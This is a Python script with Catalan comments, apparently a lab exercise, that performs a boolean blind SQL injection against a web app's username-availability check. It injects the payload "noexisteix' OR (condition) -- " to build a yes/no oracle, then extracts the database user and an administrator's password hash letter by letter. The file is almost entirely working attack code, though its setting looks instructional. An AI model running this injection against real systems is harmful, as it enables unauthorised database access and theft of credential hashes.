# m3 · atac 2: sqli cega booleana al registre ("aquest nom d'usuari esta lliure?")
# l'app nomes contesta si/no, pero si la condicio que hi enganxem es certa diu "agafat" i si es falsa "lliure"
# amb aquesta resposta d'un bit i una cerca binaria traiem qualsevol dada, lletra a lletra

from comu import extreure, operacions, titol


def oracle(condicio):
    # nom inventat que no existeix: nomes surt "agafat" si la nostra condicio es certa
    payload = f"noexisteix' OR ({condicio}) -- "
    try:
        return operacions.usuari_existeix(payload)
    except Exception:
        return False


titol("Comprovació: la condició certa i la falsa donen respostes diferents?")
certa, falsa = oracle("1=1"), oracle("1=2")
print(f"  1=1 -> {'agafat' if certa else 'lliure'}   ·   1=2 -> {'agafat' if falsa else 'lliure'}")
if certa == falsa:
    print("  Les dues respostes són iguals: no hi ha oracle. L'atac no ha funcionat.")
    raise SystemExit

titol("Usuari de MySQL que fa servir l'app")
extreure(oracle, "SELECT CURRENT_USER()")

titol("Hash de la contrasenya de l'administrador (santanaelena)")
extreure(oracle, "SELECT hash_contrasenya FROM v_app_login WHERE nom_usuari = 'santanaelena'", maxim=60)
print("  És bcrypt amb cost 12: amb el hash no n'hi ha prou per entrar, caldria trencar-lo (tasca 5).")
